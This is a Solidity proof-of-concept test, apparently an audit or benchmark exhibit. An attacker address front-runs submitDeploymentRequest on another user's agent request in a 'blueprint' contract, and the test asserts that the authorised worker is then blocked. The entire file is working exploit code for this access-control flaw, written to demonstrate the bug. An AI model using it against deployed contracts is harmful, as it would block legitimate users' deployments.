// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract SimpleNFT_149_L05_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }
}

contract Exploit_149_L05_r1 is ExhibitHarness {
    address private attacker;
    address private user;
    SimpleNFT_149_L05_r1 private nft;
    bytes32 private pid1;
    bytes32 private pid2;
    bytes32 private req1;
    bytes32 private req2;

    function _setupRequests() private {
        attacker = address(0xA77AC);
        user = address(0xBEEF);

        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        nft = new SimpleNFT_149_L05_r1();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(user, 1);
        nft.mint(user, 2);

        pid1 = keccak256("project-1");
        pid2 = keccak256("project-2");

        vm.prank(user);
        req1 = blueprint.createAgentWithNFT(pid1, "proposal-1", address(0), "server-1", 1);

        vm.prank(user);
        req2 = blueprint.createAgentWithNFT(pid2, "proposal-2", address(0), "server-2", 2);

        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");
    }

    function exploit() internal override {
        _setupRequests();

        bytes memory data1 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid1, req1
        );
        vm.prank(workerAddress);
        bool okBefore = _probe("workerSubmit", address(blueprint), data1);
        assertTrue(okBefore, "legit worker should submit before attack");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        bytes memory data2 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid2, req2
        );
        vm.prank(workerAddress);
        bool okAfter = _probe("workerSubmit", address(blueprint), data2);
        assertFalse(okAfter, "legit worker blocked after attacker pickup");
    }
}
